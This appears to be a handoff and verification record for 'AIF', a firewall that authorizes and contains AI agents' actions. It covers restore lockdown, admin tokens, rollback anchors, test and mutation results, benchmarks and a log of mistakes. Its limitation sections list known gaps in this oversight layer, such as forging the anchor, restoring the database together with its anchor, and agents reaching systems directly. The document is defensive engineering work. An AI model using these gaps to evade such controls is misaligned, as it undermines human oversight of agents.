- **Malformed requests:** a malformed request line or headers get 400/431 only if nothing was sent on that socket yet (a bug found here: 3-N).
- **Execution safety:**
  - no handler listens for client disconnect; an execution in flight continues and its result is recorded (tested: disconnect, then SUCCEEDED, then replay refused, provider saw 1 call);
  - timeout means `504` + UNKNOWN; identical retries are 409 `UNRESOLVED_EXECUTION`;
  - only `execution:resolve` holders, with a note of at least 3 characters, settle UNKNOWN (agents, auditors, analysts, approvers and other tenants refused, tested);
  - graceful shutdown stops accepting, drains in-flight requests (30 s), then closes the Firewall;
  - `kill -9` mid-payment leaves UNKNOWN after restart, retries refused, provider saw 1 call (tested).
- **Logging:** the access-log sink receives method, route template, status, duration, correlation id and source only (never headers, bodies or tokens, tested). Internal errors log only the error class and code.
- **Restore freshness:** credential checks refuse while the database cannot be proven current (3-I).
- **Mutation testing** (`repro/mutation-check-http.py`, 29 mutants H1-H29). The first run caught 24 of 29; the 5 survivors each exposed a test gap, closed with new tests (3-N), and all 29 are now caught. The router's RBAC pre-check is deliberately NOT mutated alone: removing it leaves the engine's own check, so behavior is unchanged. That redundancy is intended, and it means a mutant there would "survive" by design.
- **Not covered by this API:**
  - TLS (proxy);
  - DDoS beyond per-process limits;
  - an attacker with database or anchor-directory write access;
  - a compromised host;
  - systems the agent can reach directly;
  - MFA/SSO;
  - account lockout as a deliberate denial of service against a known account (inherent to lockout);
  - duplicate JSON keys (JSON.parse keeps the last; not detected).

### 3-I Older-backup restoration and administrator tokens (owner requirement 5)
**Exact procedure:**
1. Stop every AIF process (server and workers).
2. `node src/cli.ts restore --from <backup>`. It verifies the backup (integrity, signatures, schema), copies it into place atomically, migrates it, and runs the lockdown in one recovery transaction:
   - kill switch on for every org;
   - open approvals revoked;
   - unused authorizations expired;
   - interrupted executions marked UNKNOWN;
   - **every admin token revoked** (`revoked_by = 'system:restore-lockdown'`);
   - one audit entry per org;
   - re-anchor.

   Alternative: copy the file back manually, then `node src/cli.ts lockdown`.
3. Start the servers. Every administrator must log in again.
4. Re-apply administrator changes made after the backup: password changes and disabled users are forgotten (see the limitations below). Reconcile downstream systems for the gap.
5. Lift each org's kill switch (`PUT /v1/killswitch {on:false}`).

**Expected behavior (all tested in `test/http/restore.test.ts` and `test/sqlite/migration5.test.ts`):**
- A naively restored file, or the same old copy at another path, is refused by `server-main` with exit code 2 and "refusing to start", in every process (3 concurrent attempts).
- After `restore` or `lockdown`, these all get 401 on 2 concurrent server processes, hammered 3 times each:
  - tokens issued before the backup;
  - tokens revoked after the backup (which the old copy had forgotten);
  - tokens issued after the backup (unknown to the copy);
  - CLI API tokens.

  The same holds again after both servers restart.
- Tokens issued after recovery work and survive a restart. Agent requests get `ORG_SUSPENDED` until the kill switch is lifted.
- **While a database awaits recovery** (opened with `recovery: true`, or replaced under a running server), the API authenticates nobody:
  - login is 503;
  - every admin token and agent key is 503 (not 401, not 200);
  - health is 503;
  - the engine would also answer `RESTORE_RECOVERY_REQUIRED`.

  `AdminAuth.authenticate` throws `UNAVAILABLE` too, so the protection is in the library, not only in HTTP.

**Limitations (documented and pinned by assertions):**
- A password changed after the backup reverts to the old one.
- A user disabled after the backup is enabled again until an operator repeats the disable.
- Login throttle counters revert.
- The rollback anchor is not tamper-proof and is single-host (2.1-B).
- Restoring the database together with its anchor from the same moment defeats detection.

### 3-J Test commands and exact results
Staging battery (final code except one added test, see below), clean extraction of the staging ZIP, Node 22.23.4, `npm ci`; every log is in `aif-batch3-evidence.zip`.

| Check | Result |
|---|---|
| `npx tsc --noEmit` | exit 0 |
| `npm test` x3 | **269/269, 269/269, 269/269** (0 fail, 0 skipped, 0 cancelled) |
| `npm run test:sqlite` x2 | **67/67, 67/67** |
| Checksums, Batch 3 list (45 files under `test/`) | 45/45 OK |
| Checksums, Batch 2.1 list (27 files) | 25/27 OK; the 2 mismatches are exactly the authorized files (`migrations.test.ts`, `migration4.test.ts`) |
| Batch 1 reproductions (memory / SQLite) | 0 of 6 / 0 of 6 |
| Batch 2.1 reproductions | 0 of 6 |
| D-5 reproduction (8 x 20) | 0/160 failed opens |
| Repeated: HTTP multi-process x3 (7 each) | 3/3 green (their logs were overwritten by the SQLite multi-process logs of the same name: my mistake; re-run on the final ZIP, see below) |
| Repeated: restore x2 (3), login load x2 (4), execution x2 (18), migration 5 x3 (14) | all green |
| Repeated: SQLite multi-process x3 (10), crash x3 (5), rollback multi-process x3 (5), migrations x3 (6), init x2 (9) | all green |
| Mutation: Batch 1 | 10/10 caught |
| Mutation: SQLite (S1-S39 + deterministic-only S1, S3, S7, S29) | 43/43 caught |
| Mutation: HTTP (H1-H29) | **28/29: H17 SURVIVED** (the login concurrency gate) |
| Stray processes after the battery | none |

**H17 in the final battery.** In development it was caught; here it survived, because the gate's effect overlaps with the hasher's own bounded queue, so the tests saw it only under some timings. I added a deterministic test (`loginload.test.ts`: the number of logins inside the authentication code at once is counted and must not exceed the hasher's capacity). With it, H17 was caught 3/3 times. That added test is the ONLY difference between the staging tree and the final ZIP.

**Final archive, fresh extraction.** `aif-enforcement-core-batch3.zip` is the candidate verified here plus this paragraph in HANDOFF.md and BATCH3_VERIFICATION_REPORT.md. The candidate was extracted into an empty directory and installed with `npm ci`; the logs are in `aif-batch3-evidence.zip`, under `logs/fresh/`.

| Check | Result |
|---|---|
| `npx tsc --noEmit` | exit 0 |
| `npm test` x2 | **270/270, 270/270** (0 fail, 0 skipped) |
| `npm run test:sqlite` | **67/67** |
| Checksums, Batch 3 list (45 files) | 45/45 OK |
| Batch 1 reproductions (memory / SQLite) | 0 of 6 / 0 of 6 |
| Batch 2.1 reproductions | 0 of 6 |
| D-5 reproduction | 0/160 |
| HTTP multi-process x3 (separate logs) | 7/7, 7/7, 7/7 |
| Login load x2 | 5/5, 5/5 |
| Mutation: HTTP (H1-H29) | **29/29 caught, none survived** |
| Stray processes | none |

The Batch 1 and SQLite mutation checks (10/10 and 43/43) ran on the staging tree. Its source code is identical to the final archive (only one test file was added afterwards), and they were not repeated on the final ZIP.

### 3-K Performance measurements (sandbox: Node 22.23.4, 2 vCPU Intel Xeon @ 2.10 GHz, linux/x64, database in /tmp on a cloud VM; NOT a production claim)
**Argon2id** (`node --no-warnings bench/bench-password.ts`):
```
environment: node v22.23.4, 2 vCPU (Intel(R) Xeon(R) Processor @ 2.10GHz), linux/x64, availableParallelism 2
parameters: argon2id v=0x13 m=19456 KiB t=2 p=1 dkLen=32 salt=16
sequential (pool of 1 thread(s)): hash p50 251 / p95 289 / max 289 ms; verify p50 256 / p95 314 / max 314 ms
concurrent 4: 3.89 verifications/s; latency p50 763 / p95 1028 / max 1028 ms; event-loop max lag 6.4 ms
concurrent 16: 3.81 verifications/s; latency p50 2407 / p95 4204 / max 4204 ms; event-loop max lag 12.5 ms
for comparison, argon2idAsync on the MAIN thread (default asyncTick 10 ms), 4 concurrent: 3.24/s, event-loop max lag 55.1 ms
```
Reading: about 250 ms per production-cost hash on one worker thread, about 3.8 verifications/s on 2 vCPU. The pool keeps one core for the event loop: max lag 12.5 ms with 16 concurrent hashes, against 55 ms with only 4 run on the main thread. Under the 90-login flood (test) the health probe stayed at p50 1.5 ms, max 73 ms.

**HTTP path** (`node --no-warnings bench/bench-http.ts`, keep-alive, loopback, one process, simulated adapters):
```
environment: node v22.23.4, 2 vCPU (Intel(R) Xeon(R) Processor @ 2.10GHz), linux/x64; database files in /tmp
memory GET /v1/health                         n=1000 p50 0.34 / p95 0.67 / p99 1.72 ms  2446/s  errors 0
memory GET /v1/auth/session (admin token)     n=1000 p50 0.38 / p95 0.70 / p99 2.26 ms  2251/s  errors 0
memory POST /v1/agent/authorize (read)        n=1000 p50 0.66 / p95 1.02 / p99 1.99 ms  1365/s  errors 0
memory POST /v1/agent/submit (read)           n=1000 p50 0.66 / p95 0.96 / p99 2.00 ms  1409/s  errors 0
memory POST /v1/agent/submit (refund)         n=1000 p50 0.64 / p95 0.89 / p99 3.10 ms  1417/s  errors 0
sqlite GET /v1/health                         n=300 p50 0.41 / p95 0.61 / p99 0.82 ms  2260/s  errors 0
sqlite GET /v1/auth/session (admin token)     n=300 p50 0.48 / p95 0.64 / p99 1.06 ms  1994/s  errors 0
sqlite POST /v1/agent/authorize (read)        n=300 p50 2.83 / p95 4.03 / p99 6.59 ms  337/s  errors 0
sqlite POST /v1/agent/submit (read)           n=300 p50 5.05 / p95 7.52 / p99 11.37 ms  185/s  errors 0
sqlite POST /v1/agent/submit (refund)         n=300 p50 4.84 / p95 8.12 / p99 13.73 ms  189/s  errors 0
```
Reading:
- **HTTP layer cost:** about 0.3 ms per request (health / token check) on memory and about 0.5 ms on SQLite.
- **Full refund path on SQLite FULL:** p50 4.8 ms / p99 13.7 ms, about 190/s. Compare 2.2-E: the engine alone was about 166/s with FULL; the HTTP layer adds roughly its own overhead plus one token touch per minute.
- **The 50 ms decision-path target** is met in this sandbox. Re-measure on the production disk and behind the real proxy.

### 3-L TLS and deployment requirements (documented; NOT tested here)
- **Why TLS is required:** admin tokens, agent keys, execution tokens and passwords are bearer secrets sent in headers and bodies. Without TLS, anyone on the path can replay them. The server speaks plain HTTP only and says so at startup (`"tls":false`).
- **Topology:**
  - run `src/server-main.ts` bound to `127.0.0.1:8787` (the default, `AIF_HTTP_HOST`) or a private interface;
  - put a TLS-terminating reverse proxy (nginx, HAProxy, Envoy, or a cloud load balancer) in front;
  - expose only the proxy's 443 port; never expose 8787;
  - agents and administrators reach AIF only through the proxy;
  - protected systems accept credentials only from AIF's adapters (Batch 5).
- **Proxy configuration (nginx example):**
  ```nginx
  server { listen 443 ssl http2; ssl_protocols TLSv1.2 TLSv1.3; ssl_certificate ...; ssl_certificate_key ...;
    client_max_body_size 64k; proxy_read_timeout 120s;
    location /v1/ { proxy_pass http://127.0.0.1:8787; proxy_set_header Host $host;
      proxy_set_header X-Forwarded-For $remote_addr;   # OVERWRITE, never append the client's header
      proxy_set_header Authorization $http_authorization; proxy_buffering off; } }
  ```
- **Forwarded headers:**
  - only `X-Forwarded-For` is used, and only when the TCP peer is listed in `AIF_TRUST_PROXY` (exact addresses, e.g. `127.0.0.1`);
  - AIF takes the rightmost address not added by a trusted proxy; garbage falls back to the peer;
  - configure the proxy to SET the header (as above), so a client-written value never reaches AIF;
  - `X-Forwarded-Proto`, `Forwarded` and `X-Real-IP` are ignored;
  - spoofing is tested: with no trusted proxy, rotating `X-Forwarded-For` does not evade the per-source limit.
- **HSTS:** set `AIF_HSTS=1` only when every client uses HTTPS through the proxy.
- **CORS:** leave `AIF_CORS_ORIGINS` empty unless a browser console on a known origin needs it.
- **Secrets:**
  - signing key via `AIF_SIGNING_KEY_FILE` (mode 0600, at least 32 characters, no placeholders) from a secret manager, never an image layer or a command line;
  - admin passwords via `--password-file` (0600) or stdin, never argv;
  - tokens printed once by the CLI go straight into a secret manager.
- **Files:** `AIF_DB_PATH` on local disk, 0600; `AIF_ANCHOR_DIR` 0700 on a different directory, never backed up or restored with the database.
- **Process:** run as an unprivileged user and use one `adapterTimeoutMs` / `staleExecutionMs` for every process on a database. Send SIGTERM for shutdown (drains); a hard kill is covered by startup recovery.
- **Not tested:** any real proxy, certificates, TLS versions, header rewriting by a real proxy, network isolation, production disks.

### 3-M Known limitations and unresolved risks (in addition to 2.2-G, 2.1-G and section 13)
- **Unaudited Argon2.** `@noble/hashes`' Argon2 is not covered by its Cure53 audit (3-D). It is pure JS, so login costs about 250 ms of CPU here.
- **Per-process edge limits.** The request, credential, login and failure buckets are per process (N processes allow about N x). Only the account/source login throttle is shared.
- **Lockout as denial of service.** Anyone who knows an account's org and user id can keep it locked out for 15-minute windows.
- **Restore caveats.** Restore forgets later password changes and disables (3-I).
- **No MFA, SSO, password-breach checks or account enumeration protection for user ids beyond uniform answers.** User ids are not secret.
- **Bearer tokens without TLS are unsafe.** TLS is a deployment requirement and is untested here.
- **`touchToken` writes:** one write per token per minute (anchor I/O). Idle-timeout precision is ±60 s.
- **No route to list users or agents.** The directory port has no listing; agents are read by id.
- **No real adapters.** The production binary registers none: every tool answers `INTEGRATION_UNAVAILABLE`. A successful API response is not proof of a downstream business effect except a live adapter's `SUCCEEDED`.
- **Duplicate JSON keys are not detected.**
- **No OpenAPI document.** The route table (3-C) is generated from the code.
- **`SUPER_ADMIN` is org-scoped,** as before.

### 3-N Mistakes and corrections during Batch 3 (honesty log)
- **I miscounted the frozen-test assertions** that migration 5 affects. I asked for 8; it was 12 (I had folded the checksum pin into another item, and two more assertions only showed up in the full suite). I stopped, asked again, and applied the last 3 only after approval.
- **A real defect found by my own restore test:**
  - on a database awaiting restore recovery, a still-recent admin token was accepted (`GET /v1/auth/session` returned 200);
  - the rollback guard only blocks writes, and token verification skips its "last used" write within 60 s;
  - fixed: `Firewall.restoreBlocked()` is checked in `AdminAuth.login`, `AdminAuth.authenticate` and agent identification (503 UNAVAILABLE);
  - covered by the restore test and mutants H8/H9.
- **The `clientError` handler wrote a raw 400 after a response had already been sent** (a chunked GET body after an early 401), which corrupted the response for strict clients. Fixed to mirror Node's own rule; mutant H29.
- **Test-authoring mistakes (tests only):**
  - a work-counter race with the background dummy-hash warm-up;
  - shared password state between the memory and SQLite runs;
  - a guessed route count (≥35; it is 33);
  - burst-size arithmetic (8/min means burst 2);
  - unescaped characters in a request path;
  - a guess at the simulated adapter's call-record shape;
  - an expectation that 12 identical concurrent requests all get 409: the engine's loop containment correctly suspended the agent, and exactly one payment still happened. Split into a 4-request test and a 12-request containment test.
- **README:** I first wrote "54 routes" before counting; it is 47.
- **The first HTTP mutation run: 5 of 29 mutants SURVIVED.** Each was a test gap, not an accepted survivor; each now has a test:
  - H2: a revoked API token was untested, because the idle query re-checked revocation for login sessions only;
  - H18: the BUSY refund was unreachable over HTTP behind the concurrency gate; now tested at the library level;
  - H22: the RBAC matrix derived its expectations from the route table itself; now an independently pinned route-to-permission contract;
  - H26: disabling was "protected" only by the authentication-time disabled check; now the token rows' revocation is asserted;
  - H29: my first regression test for the `clientError` bug did not reproduce the timing (raw socket); it now uses Node's client with a chunked body, which does.
- **The final battery found H17 surviving** (the login concurrency gate), although it had been caught in development: its detection depended on timing. A deterministic test was added and H17 was then caught 3/3 times (3-J).
- **Log names collided in my battery script:** the HTTP and SQLite `multiprocess.test.ts` repeats used the same log file name, so the 3 HTTP runs' logs (all 7/7, observed live) were overwritten. They were re-run on the final ZIP under distinct names (3-J).
- **Harness slip at the baseline:** my checksum extraction kept a trailing Markdown backtick, so all 27 checks "failed" to open. Fixed and re-run: 27/27.

### 3-O Exact Batch 4 starting checkpoint and instructions (historical. The checkpoint below was used and reproduced, 4-A; the dashboard plan was SUPERSEDED by the owner's Batch 4 prompt, which made Batch 4 security validation)
**Checkpoint:**
1. Start from `aif-enforcement-core-batch3.zip` (sha256 in `BATCH3_VERIFICATION_REPORT.md` and in the delivery message), never from an older archive. Extract it into an empty directory; Node >= 22.18; `npm ci` (installs `@noble/hashes` 2.4.0 by integrity hash, plus the dev tools); `export AIF_ANCHOR_DIR=$(mktemp -d)`.
2. Run, and expect exactly:
   - `npx tsc --noEmit` exit 0;
   - `npm test` 270/270;
   - `npm run test:sqlite` 67/67;
   - `sha256sum -c` of section 16: all OK;
   - `node repro/batch1-repro.ts .` 0 of 6, also with `--import ./test/support/sqlite-default.ts`;
   - `node --no-warnings repro/batch2_1-repro.ts .` 0 of 6;
   - `node --no-warnings repro/d5-repro.ts . 8 20 db` 0 failed;
   - all three mutation scripts: none survived (`mutation-check.py`, `mutation-check-sqlite.py` including the deterministic-only pass, `mutation-check-http.py`).
3. If anything differs, stop and report it.

**Batch 4 = the dashboard (directive Phase 4)**, built ONLY on this HTTP API:
- **Modules:**
  - executive overview, live security monitor, agent management, policy control center (editor plus simulator via `/v1/policy/simulate`);
  - approval center (exact operation, parameters, impact, SoD visible), integration center (adapter status as reported: honest "unconfigured");
  - audit and compliance center (query, verify, export), incident center, provenance graph UI (`/v1/sessions/:id/provenance`; observed vs inferred);
  - organization settings for what the API supports.
- **Rules:**
  - the UI never makes a security decision and never shows simulated or estimated figures as real (for example, "financial exposure prevented" only from recorded decisions);
  - if it uses cookies it must add CSRF protection (SameSite=Strict + a CSRF token), `HttpOnly` + `Secure`, and CORS stays exact-origin;
  - any new API route goes through `assertRoutesDeclared` and the generated RBAC matrix test;
  - keep every existing test file byte-identical unless the owner authorizes a change;
  - no new migration without the owner's permission.
- **NOT in Batch 4:**
  - real adapters or notifiers (Slack, Teams, email, payment gateways, GoHighLevel, n8n, Make, MCP): Batch 5;
  - PostgreSQL or multi-host;
  - weakening any Batch 1-3 guarantee;
  - claims of compliance or production readiness.

---------------------------------------------------------------------------------------------------

## Batch 2.1 closure record (D-5 and migration 4). The Batch 2.1 chapter and the Batch 2 sections below still apply except where this chapter says otherwise.

### 2.2-A Completed work (owner decisions of 2026-11-05)
| Item | Status | Evidence |
|---|---|---|
| **D-5** concurrent first open of a new database failed with `database is locked` | **Fixed** | reproduced first: `repro/d5-repro.ts` on the Batch 2.1 code: 6/320 failed opens (8 processes, 40 rounds) and 3/360 (12 processes, full open); after the fix **0/320 and 0/480**. Failures took 0-4 ms despite a 20 s busy timeout. 9 tests in `test/sqlite/init.test.ts`, mutants S31-S34 |
| A second race uncovered by the D-5 fix: a concurrent first start misread as `UNANCHORED` | **Fixed** | found by the same stress run (1/360 after the first part of the fix); a one-snapshot read; deterministic test; mutant S33 |
| **Migration 4** `admin_tokens` | **Added** (schema only) | fresh install, real Batch 2.1 upgrade, 6-process concurrent upgrade (3 rounds), pre-upgrade backup verify + restore, downgrade refusal: 7 tests in `test/sqlite/migration4.test.ts`, mutants S35-S39 |
| Frozen-migration test | **Updated with authorization** | `test/sqlite/migrations.test.ts`: 4 lines (2.2-D) |

### 2.2-B D-5 root cause and fix
- **Root cause, demonstrated deterministically in `init.test.ts` test 1.** Switching a file that other connections can already see to WAL needs the write lock. If another connection holds it, SQLite returns `SQLITE_BUSY` at once, deliberately not calling the busy handler: its deadlock-avoidance rule for a connection that must upgrade from a read lock.
  - The Batch 2 `Db` constructor created the file at its final path (`open 'a'`) and converted it there. Concurrent creators therefore collided exactly at the conversion.
  - A file already in WAL mode accepts the pragma even while the lock is held.
- **Fix (`src/sqlite/db.ts`), structural with no delays or retries:**
  - `publishNewDatabaseFile()` builds a new file privately: a temporary file in the same directory, switched to WAL, optionally initialized, closed and fsynced. It then publishes it with `link(2)`, which fails if the target exists. The loser opens the winner's file.
  - `ensureWal()` never converts a file that is already WAL. A foreign non-WAL file that someone else has locked fails closed with an explicit message.
  - Rollback anchors are created the same way.
  - The freshness check reads "no lineage" and "empty" from one snapshot.
  - Transaction and rollback guarantees are unchanged: all Batch 2 and 2.1 suites, the mutants and the repeated runs pass.
- **Requirement:** a filesystem with hard links (local POSIX). Otherwise opening fails closed with an explicit message.

### 2.2-C Migration 4 (`src/sqlite/migrations.ts`)
`admin_tokens(id, org_id, user_id, token_hash, label, created_at, expires_at, revoked_at, revoked_by, last_used_at)`.
- `token_hash` is unique and exactly 64 lowercase hex characters: only a hash is stored.
- A composite foreign key `(user_id, org_id) -> users(id, org_id)` means a token belongs to a user of its own organization.
- `expires_at > created_at`.
- Revocation records `revoked_by` and is permanent (trigger). Identity fields are immutable and expiry can only be shortened (trigger). Rows are never deleted (trigger).
- Index on `(org_id, user_id)`.
- Checksum `5807ded06af8b09f5abd4c7d8a3f047320a1174296dbcdbdb22dfda261000415`. Migrations 1-3 are unchanged.
- **No code issues or verifies tokens yet: that is Batch 3.**

**Upgrades.** Opening an anchored Batch 2.1 database applies migration 4 as one guarded write (the rollback generation advances by exactly 1, and the anchor stays consistent). Tested on `test/fixtures/batch2.1-db`, a real database written by the Batch 2.1 code (`repro/make-batch2.1-fixture.ts`):
- every row of every pre-existing table is byte-identical, and migrations 1-3 are untouched;
- the consumed approval stays unusable, the idempotency key is still refused, the UNKNOWN payment still blocks, and spend stays 800;
- the audit and policy chains verify, and the tainted session stays tainted.

**Older backups** verify with `allowStale` (`schema.pending: [4]`) but never as current. `restore` migrates them during recovery and then locks down. An edited migration is never treated as merely pending, and a read-only handle refuses an older schema.

### 2.2-D Test changes
- **Changed with authorization:** `test/sqlite/migrations.test.ts`. Four lines changed:
  - the frozen list becomes `[1, 2, 3, 4]`, and migration 4's checksum is pinned (the three original pins are kept);
  - the upgrade test expects `[2, 3, 4]`;
  - the six-process test expects `[1, 2, 3, 4]`.
- **New:** `test/sqlite/init.test.ts` (9), `test/sqlite/migration4.test.ts` (7), `test/sqlite/stampede.ts`, `test/workers/init-worker.ts`, `test/fixtures/batch2.1-db/*`.
- All other test files are byte-identical to Batch 2.1.

### 2.2-E Results (final battery, every log kept; Node 22.23.4)
- `npm test`: **173/173** in 3 runs (157 + 16).
- `test:sqlite`: **67/67** in 2 runs.
- `tsc`: exit 0.
- Reproductions: Batch 1 0/6 on both backends; Batch 2.1 0/6; restart evidence identical.
- D-5: before 6/320 and 3/360, after 0/320 and 0/480.
- Repeated suites, all fully green: init 5/5, migration4 3/3, migrations 10/10, multiprocess 5/5, crash 8/8, rollback multi-process 5/5, deterministic 3/3, persistence 3/3, transactions 3/3, rollback 2/2.
- Mutation: Batch 1 10/10; SQLite **39/39** caught (S1-S39), plus the deterministic-only pass (S1, S3, S7, S29).
- External-payment harness (D-2): 32/32 unchanged.
- No stray processes left.
- Benchmarks (one run each, file DB, full-path refund): FULL 180 -> 166/s, NORMAL 235 -> 186/s versus Batch 2.1. This is a further slowdown, plausibly from the snapshot every unlocked freshness check now takes; not investigated.

### 2.2-F Mistakes and corrections during the closure
- **A test opened the fixture database in place** (read-only), which created `-wal`/`-shm` files in the fixture directory. Caught in the files-changed review before shipping: the test now reads a copy, the stray files were removed, the fixture was checked intact (integrity ok, generation = anchor generation), and the battery was restarted from scratch.
- **Leftover setup in the backup test** (an unused backup) was simplified before the final runs.
- **Mutation script note:** S3's pattern now occurs twice (`tx()` and `recoveryTx()`). The script mutates the first occurrence, which is `tx()`, the intended target, as in Batch 2.1.

### 2.2-G Remaining limitations (in addition to 2.1-G and section 13)
- D-2 is unchanged: no exactly-once external payments.
- The rollback anchor is not tamper-proof; single host only.
- A hard-link-capable filesystem is required.
- Performance cost of rollback protection: see 2.2-E and 2.1-E.
- `admin_tokens` has no issuing or verification code yet.

### 2.2-H Exact Batch 3 starting checkpoint (historical: Batch 3 started here; Batch 4 starts at 3-O)
1. Start from `aif-enforcement-core-batch2.1-closed.zip` (sha256 in `BATCH2_1_CLOSURE_VERIFICATION_REPORT.md` and in the delivery message). Extract it into an empty directory; Node >= 22.18; `npm install`; `export AIF_ANCHOR_DIR=$(mktemp -d)`.
2. Run, and expect exactly:
   - `npx tsc --noEmit` exit 0;
   - `npm test` 173/173;
   - `npm run test:sqlite` 67/67;
   - `sha256sum -c` of section 16: all OK;
   - `node repro/batch1-repro.ts .` 0 of 6 (also with `--import ./test/support/sqlite-default.ts`);
   - `node --no-warnings repro/batch2_1-repro.ts .` 0 of 6;
   - `node --no-warnings repro/d5-repro.ts . 8 20 db` 0 failed;
   - `python3 repro/mutation-check.py` none survived;
   - `python3 repro/mutation-check-sqlite.py` none survived, including the deterministic-only pass.
3. If any number differs, stop and report it. Then follow section 15. The schema needed for admin tokens (migration 4) already exists, so Batch 3 adds code, not a migration, for token issuing and verification.

---------------------------------------------------------------------------------------------------

## Batch 2.1 record (security closure). Sections 1-14 below are the Batch 2 record and stay valid except where this chapter says otherwise.

### 2.1-A Completed work

| Defect | Status | Evidence |
|---|---|---|
| **D-1** restoring an older backup did not enforce lockdown; the rolled-back database passed `verify` | **Fixed** | reproduced first: `repro/batch2_1-repro.ts` = **6 of 6** on the Batch 2 code, **0 of 6** now (in place, new path, restart, separate process, verify). 19 in-process + 5 multi-process rollback tests, 2 strengthened Batch 2 tests, 16 new mutants (S15-S26, S29, S30) |
| **D-3** library accepted 16-character keys, CLI required 32 | **Fixed** | `src/keys.ts` is the only rule, used by `new Firewall()` and `loadSigningKey()`; `test/keys.test.ts` checks library = CLI env = CLI key file for 18 keys; mutants S27/S28 |
| **D-4** some mutations caught only by unit tests or timing-dependent races | **Fixed** | `test/sqlite/deterministic.test.ts` forces the interleavings explicitly; a deterministic-only mutation pass catches S1, S3, S7 and S29 with no race test involved |
| **D-2** no exactly-once external payments | **Unchanged, documented limitation** | the external-payment harness from the Batch 2 verification re-run on this tree: same 32/32 results |

### 2.1-B Rollback protection: design and trust model (`src/sqlite/anchor.ts`)
- **Why an external anchor.** A marker stored only inside the database cannot detect the database being replaced by an older copy of itself, because the copy carries an older but consistent marker.
- **Lineage and generation.** Each protected database has a random lineage id and a generation counter in table `aif_lineage`. It is created outside the versioned migrations, because the frozen-migration test pins the list to `[1, 2, 3]`. Triggers forbid deleting it, changing the lineage, or moving the generation backward.
- **The anchor.** Each lineage has a separate SQLite file, `<AIF_ANCHOR_DIR>/<lineage>.anchor.db`:
  - the directory is created 0700, and its owner and permissions are checked;
  - the file is 0600 and every row is checksummed;
  - it records the last committed generation and any announced, unconfirmed one.
- **Default location.** `AIF_ANCHOR_DIR` defaults to `~/.aif/anchors` for the library. The CLI requires it explicitly and refuses the database directory.
- **Write protocol.** Each write transaction that changes something follows three steps under the anchor's own SQLite write lock. That lock serializes every writer of the lineage on this host, even across different database files.
  1. Announce the next generation.
  2. Commit the database.
  3. Confirm the generation.
- **Checks.** Freshness is checked at open, at the start of every transaction, and again under the anchor lock before commit. The gateway also refuses up front with `RESTORE_RECOVERY_REQUIRED` / `FAILED_CLOSED`, before any write. Autocommit writes outside a transaction go through the same path.
- **Consistent unlocked reads.** An unlocked freshness read takes a consistent view: database, then anchor, then database again. A concurrent commit therefore cannot look like a rollback (see 2.1-F).
- **Statuses.** `FRESH` is the only status that enforces. `NEW` covers an empty database, the only kind anchored automatically. Everything else fails closed:
  - `ROLLBACK`, `DIVERGED`, `FORK_SUSPECTED`, `ANCHOR_BEHIND`;
  - `ANCHOR_MISSING`, `ANCHOR_INVALID`, `ANCHOR_INSECURE`;
  - `UNANCHORED`: a non-empty database without lineage. It is never adopted silently; only an explicit recovery adopts it, and it keeps the kill switch on.
- **Recovery.** Only `Db.recoveryTx` (used by `postRestoreLockdown`, `cli.ts lockdown`, `cli.ts restore`) may write while blocked. It runs the lockdown and re-anchors that file as the authoritative state in one database transaction. A recovery that fails part-way leaves the database blocked.
- **Trust limits:**
  - **Forgery.** Whoever can write the anchor directory can delete it (fail closed) or forge it; the checksum stops corruption and naive edits, not a deliberate rewrite (a test demonstrates this).
  - **Restoring both.** Restoring the database together with its anchor from the same moment defeats the check.
  - **Scope.** Single host only.
  - **Raw handles.** A raw `Db` handle (tests, tooling) has no guard.
  - **Signing key.** The anchor is not keyed by the signing key, because an existing Batch 2 test reopens a database with a different key and expects per-object failures. Keying it would have refused that open wholesale.

### 2.1-C Files changed vs `aif-enforcement-core-batch2.zip`
New:
- `src/sqlite/anchor.ts` (264 lines), `src/keys.ts`;
- `test/sqlite/rollback.test.ts` (19 tests), `test/sqlite/rollback-multiprocess.test.ts` (5), `test/sqlite/deterministic.test.ts` (4), `test/keys.test.ts` (2);
- `test/sqlite/rb.ts` (helpers), `test/workers/rollback-worker.ts`, `repro/batch2_1-repro.ts`;
- `BATCH2_1_FINAL_VERIFICATION_REPORT.md`.

Modified:
- `src/sqlite/db.ts` (+34/-5): guard hooks in `tx()`, `recoveryTx()`, guarded autocommit `run()`.
- `src/sqlite/index.ts` (+47/-11): open logic, `recovery` option, `anchorDir` option, `restoreState()`, `verifyDatabase(.., {anchorDir, allowStale})` with `freshness`, lockdown via `recoveryTx`.
- `src/gateway.ts` (+16/-1): `restoreBlock()` before any work in `authorize`/`execute`; recovery skipped while blocked; `validateSigningKey`.
- `src/ports.ts` (+2): optional `Backend.restoreState()`.
- `src/config.ts` (+3/-3): same key rule.
- `src/cli.ts` (+45/-11): `AIF_ANCHOR_DIR` required; `restore`, `anchor-status`, `verify --allow-stale`.
- `repro/mutation-check-sqlite.py` (+34/-6): S15-S30, a private anchor dir per mutant, deterministic-only pass.
- `README.md`, `HANDOFF.md`.
- `test/sqlite/persistence.test.ts` (+25/-11): only the two authorized tests (2.1-D).

All other files are byte-identical to Batch 2.

### 2.1-D The two Batch 2 tests whose expectations changed (authorized by the owner)
Both tests in `test/sqlite/persistence.test.ts` asserted the D-1 vulnerability itself: an older backup opened at another path served normally, and in the second test the same approval paid twice. Their titles and scenarios are kept; the assertions now require the safe behavior.
1. **`backup: an online snapshot verifies, is independent of later changes, serves requests when restored, and tampering is detected`.**
   - Was: the older backup opened normally and served a read.
   - Now: it is refused at open; `verify` reports `ROLLBACK` (and passes integrity with `allowStale`). In recovery mode it can be inspected, but a read and a payment both return `FAILED_CLOSED` / `RESTORE_RECOVERY_REQUIRED` with no adapter call. After `postRestoreLockdown` and lifting the kill switch it serves again, and the superseded original is then refused.
2. **`restore is DANGEROUS without lockdown (an old backup forgets consumed approvals); postRestoreLockdown closes the hole`.**
   - Was: the naive restore paid with the already-used approval (`EXECUTED`, 1 payment).
   - Now: the naive restore is refused at open; a recovery-mode copy still shows the approval `APPROVED` but cannot pay (`FAILED_CLOSED`, 0 payments). The lockdown half of the test is unchanged except that the copy is opened with `recovery: true`.

Old checksum `aaedd89ce10b085cb554fa59b8c7520cc06722fc3d98a986047075e213ea2d07`, new checksum in section 16. No other existing test was modified, removed, skipped or weakened; the other 13 Batch 2 test files are byte-identical.

### 2.1-E Results
See `BATCH2_1_FINAL_VERIFICATION_REPORT.md` for every command and its exact output. Summary (Node 22.23.4):
- `npm test`: **157/157** in 3 runs (127 existing + 30 new).
- `test:sqlite`: **67/67** in 2 runs.
- `tsc` exit 0.
